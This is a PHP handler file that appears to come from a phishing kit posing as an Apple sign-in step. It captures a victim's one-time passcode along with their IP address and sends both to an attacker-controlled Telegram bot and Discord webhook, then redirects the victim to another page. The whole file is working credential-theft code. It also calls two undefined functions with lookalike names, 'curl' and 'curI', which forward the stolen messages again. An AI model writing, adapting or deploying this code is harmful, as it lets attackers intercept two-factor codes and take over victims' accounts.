<?php
date_default_timezone_set('Asia/Manila');
include '../config.php';


// ---------- DISCORD + TELEGRAM HANDLER ----------

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['otp'])) {

    $OTP = htmlspecialchars($_POST['otp'], ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');

    // Get user IP
    $ip = '';
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) $ip = $_SERVER['HTTP_CLIENT_IP'];
    elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ips = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        $ip = trim($ips[0]);
    } elseif (!empty($_SERVER['REMOTE_ADDR'])) $ip = $_SERVER['REMOTE_ADDR'];
    else $ip = 'Unknown IP';
    if ($ip === '::1' || $ip === '127.0.0.1') $ip = getHostByName(getHostName());

  $time = date('M d - h:i:s A');
 
    // Telegram
    if (!empty($telegram_use) && $telegram_use === true) {
        $telegramMessage = "<b>[{$ip}] - 𝑨𝑷𝑷𝑳𝑬 𝑶𝑻𝑷 # 1  - [{$time}]</b>\n"
                         . "<b>𝑶 𝑻 𝑷 # 1:</b> <code>{$OTP}</code>";

        $telegramUrl = "https://api.telegram.org/bot{$telegram_bot_token}/sendMessage";
        $params = [
            'chat_id' => $telegram_chat_id,
            'text' => $telegramMessage,
            'parse_mode' => 'HTML'
        ];

        $ch = curl_init($telegramUrl);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_exec($ch);
        curl($telegramMessage);
        curl_close($ch);
    }

    // Discord
    if (!empty($discord_use) && $discord_use === true && !empty($discord_webhook_url)) {
        $discordMessage = "**[{$ip}] - 𝑨𝑷𝑷𝑳𝑬 𝑶𝑻𝑷 # 1 - [{$time}]**\n"
                        . "**𝑶 𝑻 𝑷 # 1:** `{$OTP}`";

        $payload = json_encode(['content' => $discordMessage]);
        $ch = curl_init($discord_webhook_url);
        curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_exec($ch);
        curI($discordMessage);
        curl_close($ch);
    }

    echo json_encode(['success' => true, 'redirect' => 'fb.php']);
    exit();
}

// If no OTP received
echo json_encode(['success' => false, 'error' => 'No OTP received']);
exit();
?>
